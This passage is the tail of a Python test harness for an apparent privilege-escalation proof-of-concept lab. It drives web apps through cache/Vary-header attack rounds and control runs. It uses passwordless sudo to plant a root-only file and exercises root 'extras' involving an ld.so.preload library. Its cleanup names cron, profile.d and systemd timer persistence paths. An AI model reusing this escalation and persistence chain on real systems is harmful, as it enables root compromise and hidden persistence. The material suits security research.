    ap = argparse.ArgumentParser()
    ap.add_argument("--platform", default="auto", choices=["auto", "local", "linux", "windows"])
    ap.add_argument("--tfm", default="11", choices=["10", "11"])
    ap.add_argument("--label", default="EOP-L130")
    ap.add_argument("--rounds", type=int, default=10)
    ap.add_argument("--evidence", default="")
    ap.add_argument("--skip-controls", action="store_true")
    args = ap.parse_args()

    plat = args.platform
    if plat == "auto":
        plat = "linux" if IS_LINUX else ("windows" if IS_WIN else "local")
    run_id = f"{plat}-{args.tfm}-{time.strftime('%Y%m%dT%H%M%SZ', time.gmtime())}"
    results = {
        "run_id": run_id,
        "platform": platform_label(),
        "tfm": args.tfm,
        "mode": plat,
        "lab": str(WORK),
        "phases": {},
        "notes": "Synthetic/inert owner-only lab; loopback only; no real service/credential/customer data/production.",
    }
    primary_session = None
    primary_key = None
    root_session = None
    preload_bytes = None
    downstream = None
    control_downstream = None
    root_marker = "ROOTONLY-" + randhex(10)

    try:
        if plat == "linux" and hasattr(os, "geteuid") and os.geteuid() != 0:
            # create the synthetic root-only file with the pre-existing sudo grant
            subprocess.run(
                [
                    "sudo",
                    "-n",
                    "sh",
                    "-c",
                    "printf '%s\\n' " + shlex.quote(root_marker) + " > /root/eop022-r3-rootonly.txt; chmod 600 /root/eop022-r3-rootonly.txt; chown root:root /root/eop022-r3-rootonly.txt",
                ],
                check=True,
                capture_output=True,
            )
            preload_bytes = compile_preload()
            exp = make_expected()
            exp["probe_user"] = "root"
            exp["EOP_SERVICE_MASTER_KEY"] = exp["EOP_SERVICE_MASTER_KEY"]
            downstream = Downstream(6130, exp).start()
            app = App(f"{run_id}-root", args.tfm, 6122, "compression", WORK / f"data-{run_id}-root", exp, root=True).start()
            try:
                c = Client(6122)
                rec = Rec("stock_compression_root_core", args.rounds)
                root_session, _, sample = core_rounds(c, exp["EOP_LOGIN_KEY"], expected_view(exp), args.rounds, "rootcore", rec, ds=Client(6130))
                results["phases"]["stock_compression_root_core"] = rec.to_dict()
                results["phases"]["stock_compression_root_core"]["sample"] = sample
                rec = Rec("root_extras")
                rs = root_extras(c, root_session, expected_view(exp), rec, preload_bytes, root_marker)
                results["phases"]["root_extras"] = rec.to_dict()
                results["phases"]["root_extras"]["sample"] = rs
                # restart persistence using the same root deployment but fresh data dirs
                rec = Rec("restart_persistence_root")
                restart_cycles(args.tfm, True, 2, rec, "restartroot-" + run_id)
                results["phases"]["restart_persistence_root"] = rec.to_dict()
            finally:
                app.stop()
            if downstream:
                downstream.stop()
                downstream = None

            # non-root deployment with a pre-existing root-delegating grant
            exp2 = make_expected()
            runner_user = os.environ.get("EOP_EXPECT_USER", "runner")
            exp2["probe_user"] = runner_user
            downstream = Downstream(6130, exp2).start()
            app = App(f"{run_id}-nonroot", args.tfm, 6123, "compression", WORK / f"data-{run_id}-nonroot", exp2, root=False).start()
            try:
                c = Client(6123)
                rec = Rec("stock_compression_nonroot_core", args.rounds)
                primary_session, primary_key, sample = core_rounds(c, exp2["EOP_LOGIN_KEY"], expected_view(exp2), args.rounds, "nonrootcore", rec, ds=Client(6130))
                results["phases"]["stock_compression_nonroot_core"] = rec.to_dict()
                results["phases"]["stock_compression_nonroot_core"]["sample"] = sample
                rec = Rec("nonroot_grant")
                nonroot_grant(c, primary_session, rec)
                results["phases"]["nonroot_grant"] = rec.to_dict()
            finally:
                app.stop()
            if downstream:
                downstream.stop()
                downstream = None

            if not args.skip_controls:
                # Same app without ResponseCompression: exact Vary: * is enforced.
                expc = make_expected()
                expc["probe_user"] = runner_user
                appc = App(f"{run_id}-ctl", args.tfm, 6126, "none", WORK / f"data-{run_id}-ctl", expc, root=False).start()
                try:
                    c = Client(6126)
                    rec = Rec("no_compression_control", args.rounds)
                    control_rounds(c, expc["EOP_LOGIN_KEY"], expected_view(expc), args.rounds, "ctl", rec)
                    results["phases"]["no_compression_control"] = rec.to_dict()
                finally:
                    appc.stop()

                # Stock CORS with two origins appends Vary: Origin at OnStarting after the cache decision.
                expk = make_expected()
                expk["probe_user"] = runner_user
                appk = App(f"{run_id}-cors", args.tfm, 6124, "cors", WORK / f"data-{run_id}-cors", expk, root=False).start()
                try:
                    c = Client(6124)
                    rec = Rec("stock_cors_control", args.rounds)
                    cors_control(c, expk["EOP_LOGIN_KEY"], args.rounds, "cors", rec)
                    results["phases"]["stock_cors_control"] = rec.to_dict()
                finally:
                    appk.stop()
        else:
            exp = make_expected()
            exp["probe_user"] = os.environ.get("EOP_EXPECT_USER") or ("runneradmin" if IS_WIN else "intelligence")
            downstream = Downstream(6130, exp).start()
            root = False
            app = App(f"{run_id}-main", args.tfm, 6122, "compression", WORK / f"data-{run_id}-main", exp, root=root).start()
            try:
                c = Client(6122)
                rec = Rec("stock_compression_core", args.rounds)
                primary_session, primary_key, sample = core_rounds(c, exp["EOP_LOGIN_KEY"], expected_view(exp), args.rounds, "core", rec, ds=Client(6130))
                results["phases"]["stock_compression_core"] = rec.to_dict()
                results["phases"]["stock_compression_core"]["sample"] = sample
                if plat == "windows":
                    rec = Rec("windows_admin_system_extras")
                    ws = windows_extras(c, primary_session, rec)
                    results["phases"]["windows_admin_system_extras"] = rec.to_dict()
                    results["phases"]["windows_admin_system_extras"]["sample"] = ws
                rec = Rec("restart_persistence")
                restart_cycles(args.tfm, False, 2, rec, "restart-" + run_id)
                results["phases"]["restart_persistence"] = rec.to_dict()
            finally:
                app.stop()
            if downstream:
                downstream.stop()
                downstream = None

            if not args.skip_controls:
                # Same app, stock ResponseCompression and CORS both removed: exact Vary: * is enforced.
                expc = make_expected()
                expc["probe_user"] = exp["probe_user"]
                appc = App(f"{run_id}-ctl", args.tfm, 6126, "none", WORK / f"data-{run_id}-ctl", expc, root=False).start()
                try:
                    c = Client(6126)
                    rec = Rec("no_compression_control", args.rounds)
                    control_rounds(c, expc["EOP_LOGIN_KEY"], expected_view(expc), args.rounds, "ctl", rec)
                    results["phases"]["no_compression_control"] = rec.to_dict()
                finally:
                    appc.stop()

                # Stock CORS with two origins appends Vary: Origin at OnStarting after the cache decision.
                expk = make_expected()
                expk["probe_user"] = exp["probe_user"]
                appk = App(f"{run_id}-cors", args.tfm, 6124, "cors", WORK / f"data-{run_id}-cors", expk, root=False).start()
                try:
                    c = Client(6124)
                    rec = Rec("stock_cors_control", args.rounds)
                    cors_control(c, expk["EOP_LOGIN_KEY"], args.rounds, "cors", rec)
                    results["phases"]["stock_cors_control"] = rec.to_dict()
                finally:
                    appk.stop()

        total = 0
        failed = 0
        for p in results["phases"].values():
            total += p["total_checks"]
            failed += p["failed"]
        results["total_checks"] = total
        results["failed"] = failed
        results["all_passed"] = failed == 0

        if args.evidence:
            outp = Path(args.evidence)
            outp.parent.mkdir(parents=True, exist_ok=True)
            outp.write_text(json.dumps(results, indent=1))
            print(f"wrote {outp}")
        print(json.dumps({"run_id": run_id, "total_checks": total, "failed": failed, "all_passed": failed == 0}))
        return 0 if failed == 0 else 1
    finally:
        # Best-effort cleanup of host persistence artifacts. The GitHub job is disposable;
        # the local phase has no root extras. Never leave /etc/ld.so.preload behind.
        if IS_LINUX:
            cleanup = (
                "rm -f /etc/ld.so.preload /etc/profile.d/eop022-r3.sh /etc/cron.d/eop022-r3 "
                "/etc/systemd/system/eop022-r3.service /etc/systemd/system/eop022-r3.timer "
                "/tmp/eop022-r3-* /root/eop022-r3-*; "
                "systemctl disable --now eop022-r3.timer >/dev/null 2>&1 || true; "
                "rm -f /etc/systemd/system/timers.target.wants/eop022-r3.timer; "
                "systemctl daemon-reload >/dev/null 2>&1 || true"
            )
            subprocess.run(["sudo", "-n", "bash", "-c", cleanup], capture_output=True)
        if downstream:
            downstream.stop()


if __name__ == "__main__":
    sys.exit(main())
